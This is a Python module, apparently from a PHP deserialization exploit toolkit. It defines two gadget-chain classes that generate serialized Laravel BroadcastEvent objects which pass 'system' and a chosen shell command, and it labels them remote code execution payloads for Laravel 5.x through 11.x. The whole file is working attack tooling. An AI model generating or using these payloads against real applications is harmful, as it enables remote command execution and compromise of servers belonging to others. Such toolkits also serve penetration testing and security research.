from .base import GadgetChain, PHPObject

class LaravelRCE1(GadgetChain):
    def __init__(self, command='id'):
        super().__init__(command)
        self.function = 'system'
    
    @property
    def name(self):
        return 'Laravel/RCE1'
    
    @property
    def version(self):
        return '5.4.0 <= 11.x'
    
    @property
    def type(self):
        return 'RCE'
    
    def generate(self):
        broadcast_event = PHPObject('Illuminate\\\\Broadcasting\\\\BroadcastEvent')
        broadcast_event.add_property('connection', self.function)
        broadcast_event.add_property('queue', self.command)
        return broadcast_event.serialize().encode('utf-8')

class LaravelRCE1Simple(GadgetChain):
    def __init__(self, command='id'):
        super().__init__(command)
    
    @property
    def name(self):
        return 'Laravel/RCE1-Simple'
    
    @property
    def version(self):
        return '5.x - 11.x'
    
    @property
    def type(self):
        return 'RCE'
    
    def generate(self):
        obj = PHPObject('Illuminate\\\\Broadcasting\\\\BroadcastEvent')
        obj.add_property('connection', 'system')
        obj.add_property('queue', self.command)
        return obj.serialize().encode('utf-8')
